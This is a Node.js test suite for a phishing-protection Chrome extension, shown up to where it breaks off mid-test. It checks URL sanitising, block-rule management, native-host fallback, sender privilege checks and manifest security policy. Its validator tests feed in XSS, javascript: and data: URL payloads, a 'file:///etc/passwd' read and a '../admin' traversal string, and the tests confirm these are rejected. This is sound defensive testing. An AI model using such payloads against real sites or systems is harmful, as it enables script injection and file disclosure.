import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";
import crypto from "node:crypto";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";

const require = createRequire(import.meta.url);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const EXT_DIR = path.resolve(__dirname, "../chrome_extension");
const utils = require("../chrome_extension/ext_utils.js");

function createBackgroundHarness({
  nativeHandler,
  failNative = false,
  initialLocal = {},
  initialSession = {},
  initialDynamicRules = [],
  permittedOrigins = null,
  tabSnapshotHtml = null,
  failLocalQuotaOnce = false,
  prepareChannelReady = true
}) {
  const localStore = { ...initialLocal };
  const sessionStore = { ...initialSession };
  const dynamicRules = new Map();
  for (const r of initialDynamicRules) {
    dynamicRules.set(r.id, r);
  }
  const registeredContentScripts = new Map();
  let quotaFailPending = Boolean(failLocalQuotaOnce);
  const listeners = {
    onInstalled: [],
    onStartup: [],
    onStorageChanged: [],
    onBeforeNavigate: [],
    onCommitted: [],
    onCompleted: [],
    onContextMenuClicked: [],
    onTabRemoved: [],
    onMessage: [],
    onAlarm: [],
    onPermissionsAdded: [],
    onPermissionsRemoved: []
  };
  const alarmsCreated = [];
  const badgeState = { text: "", color: "", title: "" };
  const tabUpdates = [];
  const tabsCreated = [];
  const tabMessages = [];
  const scriptsExecuted = [];
  const orchestrationTimeline = [];
  const nativeCalls = [];

  const EXT_ID = "abcdefghijklmnopabcdefghijklmnop";

  function makeStorageArea(storeObj, isLocal = false) {
    return {
      async get(keys) {
        if (typeof keys === "string") {
          return { [keys]: storeObj[keys] };
        }
        if (Array.isArray(keys)) {
          const out = {};
          for (const k of keys) {
            if (k in storeObj) out[k] = storeObj[k];
          }
          return out;
        }
        return { ...storeObj };
      },
      async set(obj) {
        if (isLocal && quotaFailPending && "liteScanHistory" in obj) {
          quotaFailPending = false;
          const qErr = new Error("QUOTA_BYTES quota exceeded");
          qErr.name = "QuotaExceededError";
          throw qErr;
        }
        Object.assign(storeObj, obj);
      },
      async remove(keys) {
        const list = Array.isArray(keys) ? keys : [keys];
        for (const k of list) delete storeObj[k];
      }
    };
  }

  const chromeMock = {
    runtime: {
      id: EXT_ID,
      lastError: null,
      getURL: (p) => `chrome-extension://${EXT_ID}/${p}`,
      onInstalled: { addListener: (fn) => listeners.onInstalled.push(fn) },
      onStartup: { addListener: (fn) => listeners.onStartup.push(fn) },
      onMessage: { addListener: (fn) => listeners.onMessage.push(fn) },
      connectNative: () => {
        const msgListeners = [];
        const discListeners = [];
        return {
          onMessage: { addListener: (fn) => msgListeners.push(fn) },
          onDisconnect: { addListener: (fn) => discListeners.push(fn) },
          postMessage: (msg) => {
            nativeCalls.push(msg);
            const shouldFail = typeof failNative === "function" ? failNative(msg) : failNative;
            if (shouldFail) {
              chromeMock.runtime.lastError = { message: "Specified native messaging host not found." };
              queueMicrotask(() => {
                for (const fn of discListeners) fn();
                chromeMock.runtime.lastError = null;
              });
              return;
            }
            queueMicrotask(() => {
              const resp = nativeHandler(msg);
              for (const fn of msgListeners) fn(resp);
            });
          }
        };
      }
    },
    storage: {
      local: makeStorageArea(localStore, true),
      session: makeStorageArea(sessionStore, false),
      onChanged: { addListener: (fn) => listeners.onStorageChanged.push(fn) }
    },
    action: {
      async setBadgeText(opts) {
        badgeState.text = opts.text;
      },
      async getBadgeText() {
        return badgeState.text;
      },
      async setBadgeBackgroundColor(opts) {
        badgeState.color = opts.color;
      },
      async setTitle(opts) {
        badgeState.title = opts.title;
      }
    },
    contextMenus: {
      async removeAll() {},
      create() {},
      onClicked: { addListener: (fn) => listeners.onContextMenuClicked.push(fn) }
    },
    declarativeNetRequest: {
      async getDynamicRules() {
        return Array.from(dynamicRules.values());
      },
      async updateDynamicRules({ removeRuleIds = [], addRules = [] }) {
        for (const id of removeRuleIds) dynamicRules.delete(id);
        for (const r of addRules) dynamicRules.set(r.id, r);
      }
    },
    webNavigation: {
      onBeforeNavigate: { addListener: (fn) => listeners.onBeforeNavigate.push(fn) },
      onCommitted: { addListener: (fn) => listeners.onCommitted.push(fn) },
      onCompleted: { addListener: (fn) => listeners.onCompleted.push(fn) }
    },
    permissions: {
      async contains(query) {
        if (permittedOrigins === null) {
          return true;
        }
        const origins = Array.isArray(query?.origins) ? query.origins : [];
        return origins.every((o) => permittedOrigins.has(o));
      },
      onAdded: { addListener: (fn) => listeners.onPermissionsAdded.push(fn) },
      onRemoved: { addListener: (fn) => listeners.onPermissionsRemoved.push(fn) }
    },
    tabs: {
      async update(tabId, props) {
        tabUpdates.push({ tabId, ...props });
      },
      async create(props) {
        tabsCreated.push(props);
      },
      async sendMessage(tabId, payload) {
        tabMessages.push({ tabId, payload });
        orchestrationTimeline.push({
          step: "sendMessage",
          tabId,
          type: payload?.type || ""
        });
        if (payload?.type === "URL_CHECKER_GET_DOM_SNAPSHOT" && tabSnapshotHtml) {
          return { html: tabSnapshotHtml };
        }
        if (payload?.type === "URL_CHECKER_PREPARE_RUNTIME_CHANNEL") {
          return { ready: Boolean(prepareChannelReady) };
        }
        return {};
      },
      onRemoved: { addListener: (fn) => listeners.onTabRemoved.push(fn) }
    },
    scripting: {
      async executeScript(details) {
        scriptsExecuted.push(details);
        orchestrationTimeline.push({
          step: "executeScript",
          tabId: details?.target?.tabId,
          world: details?.world || "ISOLATED",
          files: details?.files || null,
          hasFunc: typeof details?.func === "function"
        });
        return [];
      },
      async registerContentScripts(scripts) {
        for (const s of scripts) {
          if (!Array.isArray(s.matches) || s.matches.length === 0) {
            throw new Error("registerContentScripts requires non-empty matches");
          }
          registeredContentScripts.set(s.id, s);
        }
      },
      async unregisterContentScripts(filter) {
        const ids = filter?.ids || Array.from(registeredContentScripts.keys());
        for (const id of ids) {
          registeredContentScripts.delete(id);
        }
      },
      async getRegisteredContentScripts(filter) {
        const ids = filter?.ids;
        const all = Array.from(registeredContentScripts.values());
        return Array.isArray(ids) ? all.filter((s) => ids.includes(s.id)) : all;
      }
    },
    alarms: {
      async create(name, info) {
        alarmsCreated.push({ name, ...info });
      },
      onAlarm: { addListener: (fn) => listeners.onAlarm.push(fn) }
    }
  };

  const sandbox = {
    chrome: chromeMock,
    URL,
    crypto,
    setTimeout,
    clearTimeout,
    console,
    importScripts: (...scriptNames) => {
      for (const scriptName of scriptNames) {
        const code = fs.readFileSync(path.join(EXT_DIR, scriptName), "utf8");
        vm.runInContext(code, ctx, { filename: scriptName });
      }
    }
  };
  sandbox.globalThis = sandbox;
  const ctx = vm.createContext(sandbox);
  const bgCode = fs.readFileSync(path.join(EXT_DIR, "background.js"), "utf8");
  vm.runInContext(bgCode, ctx, { filename: "background.js" });

  return {
    EXT_ID,
    listeners,
    localStore,
    sessionStore,
    dynamicRules,
    badgeState,
    tabUpdates,
    tabsCreated,
    tabMessages,
    scriptsExecuted,
    registeredContentScripts,
    orchestrationTimeline,
    nativeCalls,
    alarmsCreated
  };
}

// ---------------------------------------------------------------------------
// 1. Unit tests for ext_utils.js
// ---------------------------------------------------------------------------

test("stableRuleIdForUrl is deterministic and stays below preemptive DNR range (500000)", () => {
  const id1 = utils.stableRuleIdForUrl("https://evil-phish.xyz/login");
  const id2 = utils.stableRuleIdForUrl("https://evil-phish.xyz/login");
  const id3 = utils.stableRuleIdForUrl("https://other-phish.top/claim");

  assert.equal(id1, id2);
  assert.notEqual(id1, id3);
  assert.ok(id1 >= 1000 && id1 < 500000, `Unexpected rule ID: ${id1}`);
});

test("buildDnrUrlFilter strips DNR wildcards and preserves clean anchor syntax", () => {
  const { cleanHost, safeUrlFilter } = utils.buildDnrUrlFilter("https://Evil.Example/path*|test?a=1");
  assert.equal(cleanHost, "evil.example");
  assert.equal(safeUrlFilter, "||evil.example/pathtest^");
});

test("isOneTimeOrSensitiveUrl protects magic links, password resets, and unsubscribe URLs", () => {
  const sensitive = [
    "https://app.example.com/auth?token=abc123",
    "https://app.example.com/reset-password/998877",
    "https://app.example.com/verify-email?user=1",
    "https://mail.example.com/unsubscribe/xyz",
    "https://sso.example.com/oauth/callback?code=xyz",
    "https://service.example.com/login?magic=1"
  ];
  for (const u of sensitive) {
    assert.equal(utils.isOneTimeOrSensitiveUrl(u), true, `Expected sensitive: ${u}`);
  }

  const normal = [
    "https://example.com/articles/security-guide",
    "https://shop.example.org/products?page=2&sort=price",
    "https://docs.google.com/document/d/12345/edit?usp=sharing"
  ];
  for (const u of normal) {
    assert.equal(utils.isOneTimeOrSensitiveUrl(u), false, `Expected normal: ${u}`);
  }
});

test("isDomainAllowlisted matches exact host and subdomains without suffix spoofing", () => {
  const allowlist = ["company.com", "my-bank.org"];
  assert.equal(utils.isDomainAllowlisted("company.com", allowlist), true);
  assert.equal(utils.isDomainAllowlisted("mail.company.com", allowlist), true);
  assert.equal(utils.isDomainAllowlisted("evil-company.com", allowlist), false);
  assert.equal(utils.isDomainAllowlisted("company.com.evil.xyz", allowlist), false);
});

test("isValidScanId and sanitizeHttpNavUrl reject XSS/injection payloads", () => {
  assert.equal(utils.isValidScanId("0f0e0e2e-2a60-46f2-85bc-a71c4698901a"), true);
  assert.equal(utils.isValidScanId("../admin"), false);
  assert.equal(utils.isValidScanId("<script>alert(1)</script>"), false);

  assert.equal(utils.sanitizeHttpNavUrl("https://example.com/page"), "https://example.com/page");
  assert.equal(utils.sanitizeHttpNavUrl("javascript:alert(1)"), "");
  assert.equal(utils.sanitizeHttpNavUrl("data:text/html,<h1>x</h1>"), "");
  assert.equal(utils.sanitizeHttpNavUrl("file:///etc/passwd"), "");
});

// ---------------------------------------------------------------------------
// 2. Behavioral tests executing real background.js inside mocked Chrome MV3
// ---------------------------------------------------------------------------

test("background.js: preemptive DNR sync installs up to 3000 rules, cleans entire 500000..599999 segment, and respects user allowlist", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      userAllowlistDomains: ["corp-allowlisted.example"]
    },
    initialDynamicRules: [
      { id: 2500, priority: 1, action: { type: "block" }, condition: { requestDomains: ["per-url-keep.xyz"] } },
      { id: 502500, priority: 1, action: { type: "block" }, condition: { requestDomains: ["stale-mid-segment.xyz"] } },
      { id: 599999, priority: 1, action: { type: "block" }, condition: { requestDomains: ["stale-high-segment.xyz"] } }
    ],
    nativeHandler: (msg) => {
      if (msg.action === "dnr_blocklist") {
        assert.equal(msg.payload.max_domains, 3000);
        return {
          id: msg.id,
          ok: true,
          data: { domains: ["known-drainer.xyz", "corp-allowlisted.example", "openphish-hit.top"] }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  await h.listeners.onInstalled[0]();
  assert.equal(h.dynamicRules.has(2500), true, "Per-URL rule < 500000 must remain untouched");
  assert.equal(h.dynamicRules.has(502500), false, "Orphan rule at 502500 must be cleaned");
  assert.equal(h.dynamicRules.has(599999), false, "Orphan rule at 599999 must be cleaned");

  const preemptiveRules = Array.from(h.dynamicRules.values()).filter((r) => r.id >= 500000 && r.id < 600000);
  assert.equal(preemptiveRules.length, 2);
  assert.deepEqual(
    preemptiveRules.map((r) => r.condition.requestDomains[0]).sort(),
    ["known-drainer.xyz", "openphish-hit.top"]
  );
  assert.ok(preemptiveRules.every((r) => r.id >= 500000 && r.id < 600000 && r.action.type === "block"));
});

test("background.js: falls back to Lite Engine with Circuit Breaker cooldown when Native Host is unavailable, and sets '!' only on business error", async () => {
  const h = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    failNative: true
  });

  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 7,
    url: "https://paypa1-verify.xyz/login"
  });

  // Fallback to Lite Engine blocks typosquatting without setting red '!' error badge
  assert.notEqual(h.badgeState.text, "!");
  assert.equal(h.sessionStore.tabReports["7"].engine_mode, "lite");
  assert.ok(h.sessionStore.nativeHostState.unavailableUntil > Date.now());
  assert.equal(h.tabUpdates.length, 1);
  assert.match(h.tabUpdates[0].url, /warning\.html\?id=/);
  assert.equal(h.nativeCalls.length, 1);

  // Second navigation during cooldown skips Native Host completely
  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 8,
    url: "https://google.com/"
  });
  assert.equal(h.nativeCalls.length, 1);
  assert.equal(h.sessionStore.tabReports["8"].verdict, "SAFE");

  // Business error (msg.ok === false) from a working Native Host sets '!' without enabling cooldown
  const hBiz = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    nativeHandler: (msg) => ({
      id: msg.id,
      ok: false,
      error: "Invalid scan payload"
    })
  });
  await hBiz.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 9,
    url: "https://suspicious-target.xyz/login"
  });
  assert.equal(hBiz.badgeState.text, "!");
  assert.equal(hBiz.badgeState.color, "#dc2626");
  assert.match(hBiz.badgeState.title, /Ошибка защиты/);
  assert.equal(hBiz.sessionStore.nativeHostState, undefined);
});

test("background.js: sends skip_network_fetch=true for one-time links, blocks CRITICAL, and handles Allow Once", async () => {
  const h = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    nativeHandler: (msg) => {
      if (msg.action === "scan") {
        const isPhish = msg.payload.url.includes("evil-phish.xyz");
        return {
          id: msg.id,
          ok: true,
          data: {
            scan_id: "scan-abc-123",
            target_url: msg.payload.url,
            final_url: msg.payload.url,
            verdict: isPhish ? "CRITICAL" : "SAFE",
            risk_score: isPhish ? 95 : 0,
            summary: isPhish ? "Phishing" : "Safe",
            findings: []
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  // 1) Одноразовая ссылка: skip_network_fetch должен быть true
  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 11,
    url: "https://bank.example/reset-password?token=one-time-secret"
  });
  const firstScan = h.nativeCalls.find((c) => c.action === "scan");
  assert.equal(firstScan.payload.skip_network_fetch, true);
  assert.equal(h.tabUpdates.length, 0);

  // 2) Опасная страница -> warning.html + DNR-правило + session payload
  const evilUrl = "https://evil-phish.xyz/login";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 12, url: evilUrl });
  assert.equal(h.tabUpdates.length, 1);
  assert.match(h.tabUpdates[0].url, /warning\.html\?id=/);
  const evilRuleId = utils.stableRuleIdForUrl(evilUrl);
  assert.ok(h.dynamicRules.has(evilRuleId));
  assert.equal(Object.keys(h.sessionStore.warningPayloads).length, 1);

  // 3) Allow Once от warning.html снимает DNR-правило
  const allowResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_ALLOW_ONCE", url: evilUrl },
      { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/warning.html?id=1` },
      resolve
    );
  });
  assert.equal(allowResp.ok, true);
  assert.equal(h.dynamicRules.has(evilRuleId), false);

  // 4) Разделение привилегий: контент-скрипт с сайта не может вызывать URL_CHECKER_ALLOW_ONCE или URL_CHECKER_RUN_SCAN
  const forbiddenResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_ALLOW_ONCE", url: evilUrl },
      { id: h.EXT_ID, url: "https://evil-phish.xyz/login" },
      resolve
    );
  });
  assert.equal(forbiddenResp.ok, false);
  assert.equal(forbiddenResp.error, "Forbidden sender");
});

test("background.js: respects protectOneTimeLinks setting in URL_CHECKER_RUN_SCAN and context menu", async () => {
  const h = createBackgroundHarness({
    initialLocal: { protectOneTimeLinks: false },
    nativeHandler: (msg) => {
      if (msg.action === "scan") {
        return {
          id: msg.id,
          ok: true,
          data: {
            scan_id: "scan-ot-1",
            target_url: msg.payload.url,
            final_url: msg.payload.url,
            verdict: "SAFE",
            risk_score: 0,
            summary: "Safe",
            findings: []
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  const oneTimeUrl = "https://service.example/reset-password?token=secret123";
  const resp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_RUN_SCAN", url: oneTimeUrl, forceRescan: true },
      { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/popup.html` },
      resolve
    );
  });
  assert.equal(resp.ok, true);
  assert.equal(h.nativeCalls[0].payload.skip_network_fetch, false);

  h.localStore.protectOneTimeLinks = true;
  await h.listeners.onContextMenuClicked[0](
    { menuItemId: "url-checker-scan-link", linkUrl: oneTimeUrl + "&v=2" },
    { id: 5 }
  );
  const ctxCall = h.nativeCalls[h.nativeCalls.length - 1];
  assert.equal(ctxCall.payload.skip_network_fetch, true);
});

test("background.js: tiered reactions (soft_warn without DNR, runtime_guard without blocking, and TRUST_DOMAIN)", async () => {
  const h = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true, userAllowlistDomains: [] },
    nativeHandler: (msg) => {
      if (msg.action === "scan") {
        const u = msg.payload.url;
        if (u.includes("heuristic-warn.example")) {
          return {
            id: msg.id,
            ok: true,
            data: {
              scan_id: "scan-soft-1",
              target_url: u,
              final_url: u,
              verdict: "DANGEROUS",
              risk_score: 55,
              recommended_action: "soft_warn",
              summary: "Heuristic warning",
              findings: [{ title: "High-risk TLD" }]
            }
          };
        }
        if (u.includes("suspicious-blog.example")) {
          return {
            id: msg.id,
            ok: true,
            data: {
              scan_id: "scan-guard-1",
              target_url: u,
              final_url: u,
              verdict: "SUSPICIOUS",
              risk_score: 30,
              recommended_action: "runtime_guard",
              summary: "Suspicious",
              findings: [{ title: "Young domain" }]
            }
          };
        }
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  // 1) soft_warn -> открывает warning.html с action_mode=soft_warn, но НЕ ставит DNR-правило
  const softUrl = "https://heuristic-warn.example/app";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 21, url: softUrl });
  assert.equal(h.tabUpdates.length, 1);
  assert.match(h.tabUpdates[0].url, /warning\.html\?id=/);
  assert.equal(h.dynamicRules.has(utils.stableRuleIdForUrl(softUrl)), false);
  const softPayload = Object.values(h.sessionStore.warningPayloads)[0];
  assert.equal(softPayload.action_mode, "soft_warn");

  // 2) runtime_guard -> НЕ блокирует вкладку, но вооружает 3-шаговый Active Runtime Guard (ISOLATED + MAIN)
  const guardUrl = "https://suspicious-blog.example/post";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 22, url: guardUrl });
  assert.equal(h.tabUpdates.length, 1); // не изменилось!
  assert.equal(h.sessionStore.tabRuntimeGuards["22"].url, guardUrl);
  const guardMsg = h.tabMessages.find(
    (m) => m.tabId === 22 && m.payload.type === "URL_CHECKER_PREPARE_RUNTIME_CHANNEL"
  );
  assert.ok(guardMsg, "Expected URL_CHECKER_PREPARE_RUNTIME_CHANNEL message");
  assert.ok(
    h.scriptsExecuted.some((s) => s.target?.tabId === 22 && s.world === "MAIN"),
    "Expected MAIN world runtime hooks injection"
  );

  // 3) URL_CHECKER_TRUST_DOMAIN от warning.html добавляет домен в userAllowlistDomains
  const trustResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_TRUST_DOMAIN", url: softUrl },
      { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/warning.html?id=1` },
      resolve
    );
  });
  assert.equal(trustResp.ok, true);
  assert.equal(trustResp.domain, "heuristic-warn.example");
  assert.ok(h.localStore.userAllowlistDomains.includes("heuristic-warn.example"));

  // 4) Разделение привилегий: обычный сайт не может вызвать URL_CHECKER_TRUST_DOMAIN
  const forbiddenTrust = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_TRUST_DOMAIN", url: softUrl },
      { id: h.EXT_ID, url: "https://heuristic-warn.example/app" },
      resolve
    );
  });
  assert.equal(forbiddenTrust.ok, false);
  assert.equal(forbiddenTrust.error, "Forbidden sender");
});

test("buildFeedCards dynamically includes ScamSniffer, ThreatFox, and configured online threat DBs (URLScan, VT, GSB)", () => {
  const sampleFeeds = {
    tranco_count: 10000,
    tranco_updated_at: 1700000000,
    openphish_count: 300,
    openphish_updated_at: 1700000000,
    urlhaus_count: 23301,
    urlhaus_updated_at: 1700000000,
    threatfox_count: 0,
    threatfox_updated_at: 0,
    scamsniffer_count: 95400,
    scamsniffer_updated_at: 1700000000,
    metamask_count: 121552,
    metamask_updated_at: 1700000000,
    last_errors: {}
  };
  const fmt = () => "только что";

  // 1) Без онлайн-ключей — 6 локальных баз; ThreatFox без ключа показывает "требует Auth-Key"
  const baseCards = utils.buildFeedCards({
    feeds: sampleFeeds,
    apiKeysStatus: {},
    enableReputation: true,
    formatRelativeTime: fmt
  });
  assert.deepEqual(
    baseCards.map((c) => c.key),
    ["tranco", "openphish", "urlhaus", "threatfox", "scamsniffer", "metamask"]
  );
  assert.ok(baseCards.every((c) => c.kind === "local"));
  assert.match(baseCards.find((c) => c.key === "threatfox").subText, /требует Auth-Key/);
  assert.equal(baseCards.find((c) => c.key === "scamsniffer").title, "Web3-дрейнеры (ScamSniffer)");

  // С заданным единым ключом urlhaus_auth_key при threatfox_updated_at=0 -> "ожидает обновления"
  const withAbuseChKey = utils.buildFeedCards({
    feeds: sampleFeeds,
    apiKeysStatus: { urlhaus_auth_key: { configured: true } },
    enableReputation: true,
    formatRelativeTime: fmt
  });
  assert.match(withAbuseChKey.find((c) => c.key === "threatfox").subText, /ожидает обновления/);

  // 2) С подключённым ключом URLScan.io (с квотой) — динамически добавляется карточка URLScan.io
  const withUrlscan = utils.buildFeedCards({
    feeds: sampleFeeds,
    apiKeysStatus: {
      urlscan_api_key: {
        configured: true,
        quota: { day_used: 4, day_limit: 1000, cooldown_remaining_sec: 0 }
      }
    },
    enableReputation: true,
    formatRelativeTime: fmt
  });
  assert.deepEqual(
    withUrlscan.map((c) => c.key),
    ["tranco", "openphish", "urlhaus", "threatfox", "scamsniffer", "metamask", "urlscan"]
  );
  const urlscanCard = withUrlscan.find((c) => c.key === "urlscan");
  assert.equal(urlscanCard.title, "Онлайн-база (URLScan.io)");
  assert.equal(urlscanCard.valueText, "Онлайн API");
  assert.equal(urlscanCard.kind, "online");
  assert.equal(urlscanCard.state, "active");
  assert.equal(urlscanCard.subText, "Ключ активен · сегодня 4/1000 · кэш 6 ч");

  // 3) Все три онлайн-ключа при включённой и выключенной онлайн-репутации
  const allOnlineKeys = {
    urlscan_api_key: {
      configured: true,
      quota: { day_used: 12, day_limit: 1000, cooldown_remaining_sec: 30 }
    },
    virustotal_api_key: {
      configured: true,
      quota: { day_used: 2, day_limit: 500, cooldown_remaining_sec: 0 }
    },
    google_safe_browsing_key: { configured: true }
  };

  const activeAll = utils.buildFeedCards({
    feeds: sampleFeeds,
    apiKeysStatus: allOnlineKeys,
    enableReputation: true,
    formatRelativeTime: fmt
  });
  assert.deepEqual(
    activeAll.map((c) => c.key),
    ["tranco", "openphish", "urlhaus", "threatfox", "scamsniffer", "metamask", "urlscan", "virustotal", "gsb"]
  );
  assert.ok(activeAll.find((c) => c.key === "urlscan").subText.includes("пауза 30с"));
  assert.equal(
    activeAll.find((c) => c.key === "virustotal").subText,
    "Ключ активен · сегодня 2/500 · кэш 6 ч"
  );
  assert.equal(
    activeAll.find((c) => c.key === "gsb").subText,
    "Ключ активен · проверка в реальном времени"
  );

  const pausedAll = utils.buildFeedCards({
    feeds: sampleFeeds,
    apiKeysStatus: allOnlineKeys,
    enableReputation: false,
    formatRelativeTime: fmt
  });
  for (const k of ["urlscan", "virustotal", "gsb"]) {
    const card = pausedAll.find((c) => c.key === k);
    assert.equal(card.state, "paused");
    assert.equal(card.valueText, "Приостановлена");
    assert.equal(card.subText, "Онлайн-репутация выключена в настройках");
  }
});

test("background.js: disabling Auto-Guard clears both preemptive and per-URL DNR rules, alarms sync DNR, and tabReports live in session storage", async () => {
  const h = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    nativeHandler: (msg) => {
      if (msg.action === "dnr_blocklist") {
        return {
          id: msg.id,
          ok: true,
          data: { domains: ["preemptive-phish.xyz"] }
        };
      }
      if (msg.action === "scan") {
        return {
          id: msg.id,
          ok: true,
          data: {
            scan_id: "scan-crit-1",
            target_url: msg.payload.url,
            final_url: msg.payload.url,
            verdict: "CRITICAL",
            risk_score: 96,
            summary: "Critical phishing",
            findings: []
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  // 1) onInstalled creates periodic DNR sync alarm and installs preemptive rule
  await h.listeners.onInstalled[0]();
  assert.ok(h.alarmsCreated.some((a) => a.name === "url-checker-sync-dnr" && a.periodInMinutes === 60));
  assert.equal(h.dynamicRules.size, 1);

  // 2) CRITICAL navigation adds a per-URL rule (1000..499999) and stores tabReports in session storage
  const evilUrl = "https://per-url-block.xyz/login";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 42, url: evilUrl });
  const perUrlRuleId = utils.stableRuleIdForUrl(evilUrl);
  assert.ok(h.dynamicRules.has(perUrlRuleId));
  assert.equal(h.dynamicRules.size, 2);
  assert.equal(h.localStore.tabReports, undefined);
  assert.equal(h.sessionStore.tabReports["42"].scan_id, "scan-crit-1");

  // 3) Alarm triggers DNR resync
  const beforeAlarmCalls = h.nativeCalls.filter((c) => c.action === "dnr_blocklist").length;
  await h.listeners.onAlarm[0]({ name: "url-checker-sync-dnr" });
  const afterAlarmCalls = h.nativeCalls.filter((c) => c.action === "dnr_blocklist").length;
  assert.equal(afterAlarmCalls, beforeAlarmCalls + 1);

  // 4) Disabling Auto-Guard clears ALL managed DNR rules (both preemptive and per-URL)
  h.localStore.autoGuardEnabled = false;
  await h.listeners.onStorageChanged[0]({ autoGuardEnabled: { oldValue: true, newValue: false } }, "local");
  assert.equal(h.dynamicRules.size, 0);

  // 5) Closing tab removes its session report
  await h.listeners.onTabRemoved[0](42);
  assert.equal("42" in h.sessionStore.tabReports, false);
});

test("manifest.json: MV3 permissions, strict CSP, and CWS readiness", () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(EXT_DIR, "manifest.json"), "utf8"));
  assert.equal(manifest.manifest_version, 3);
  assert.ok(manifest.name.length > 0 && manifest.name.length <= 75);
  assert.ok(manifest.description.length > 0 && manifest.description.length <= 132);
  assert.ok(Boolean(manifest.minimum_chrome_version));
  assert.ok(manifest.permissions.includes("alarms"));
  assert.deepEqual(manifest.optional_host_permissions, ["http://*/*", "https://*/*"]);
  assert.equal(manifest.web_accessible_resources, undefined);

  const csp = manifest.content_security_policy?.extension_pages || "";
  assert.ok(csp.includes("script-src 'self'"));
  assert.ok(csp.includes("object-src 'none'"));
  assert.ok(csp.includes("style-src 'self'"));
  assert.equal(csp.includes("unsafe-inline"), false);
  assert.equal(csp.includes("unsafe-eval"), false);

  for (const relIcon of Object.values(manifest.icons || {})) {
    assert.ok(fs.existsSync(path.join(EXT_DIR, relIcon)), `Missing icon: ${relIcon}`);
  }

  // No inline <style> or inline <script> in any HTML page
  for (const name of ["popup.html", "dashboard.html", "warning.html"]) {
    const html = fs.readFileSync(path.join(EXT_DIR, name), "utf8");
    assert.equal(/<style\b/i.test(html), false, `${name} must not contain inline <style>`);
    assert.equal(/<script(?![^>]*\bsrc=)[^>]*>/i.test(html), false, `${name} must not contain inline <script>`);
  }
  const warningHtml = fs.readFileSync(path.join(EXT_DIR, "warning.html"), "utf8");
  assert.ok(warningHtml.includes('rel="noopener noreferrer"'));
});

test("background.js: URL_CHECKER_TRUST_DOMAIN and ALLOW_ONCE reject non-http(s) schemes", async () => {
  const h = createBackgroundHarness({});
  const warningSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/warning.html?id=1` };

  const trustResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_TRUST_DOMAIN", url: "javascript:alert(1)" },
      warningSender,
      resolve
    );
  });
  assert.equal(trustResp.ok, false);

  const allowResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_ALLOW_ONCE", url: "chrome://settings" },
      warningSender,
      resolve
    );
  });
  assert.equal(allowResp.ok, false);
});

test("ui/formatters.js: domain age, bytes, relative time, and fallback checks", () => {
  const fmt = require("../chrome_extension/ui/formatters.js");
  assert.equal(fmt.formatDomainAge(null), null);
  assert.equal(fmt.formatDomainAge(5), "⚠️ Молодой домен (5 дн.)");
  assert.equal(fmt.formatDomainAge(90), "📅 Домену 3 мес.");
  assert.equal(fmt.formatDomainAge(800), "📅 Домену 2 г.");
  assert.equal(fmt.formatBytes(512), "512 Б");
  assert.equal(fmt.formatBytes(2048), "2 КБ");
  assert.equal(fmt.formatBytes(2 * 1024 * 1024), "2.0 МБ");
  assert.equal(fmt.formatRelativeTime(0), "не обновлялась");

  const checks = fmt.deriveFallbackChecks({
    network: { ssl_valid: true, domain_age_days: 10 },
    findings: [{ category: "phishing", severity: "critical", title: "Fake form" }]
  });
  assert.equal(checks.find((c) => c.id === "ssl_tls")?.status, "pass");
  assert.equal(checks.find((c) => c.id === "domain_age")?.status, "fail");
  assert.equal(checks.find((c) => c.id === "dom_phishing")?.status, "fail");
  assert.equal(checks.find((c) => c.id === "js_exploit")?.status, "pass");
});

// ---------------------------------------------------------------------------
// 3. Lite Engine Fallback, Circuit Breaker, onCompleted, DNR & Quota tests
// ---------------------------------------------------------------------------

test("background.js: URL_CHECKER_NATIVE_CALL routes health/scan/get_scan/history/metrics/demos/force_reconnect in Lite mode", async () => {
  let nativeDown = true;
  const h = createBackgroundHarness({
    failNative: () => nativeDown,
    nativeHandler: (msg) => {
      if (msg.action === "health") {
        return {
          id: msg.id,
          ok: true,
          data: { status: "ok", capabilities: { aiodns: true, playwright: true, feeds: {} } }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });
  const dashSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/dashboard.html` };
  const call = (action, payload = {}) =>
    new Promise((resolve) => {
      h.listeners.onMessage[0]({ type: "URL_CHECKER_NATIVE_CALL", action, payload }, dashSender, resolve);
    });

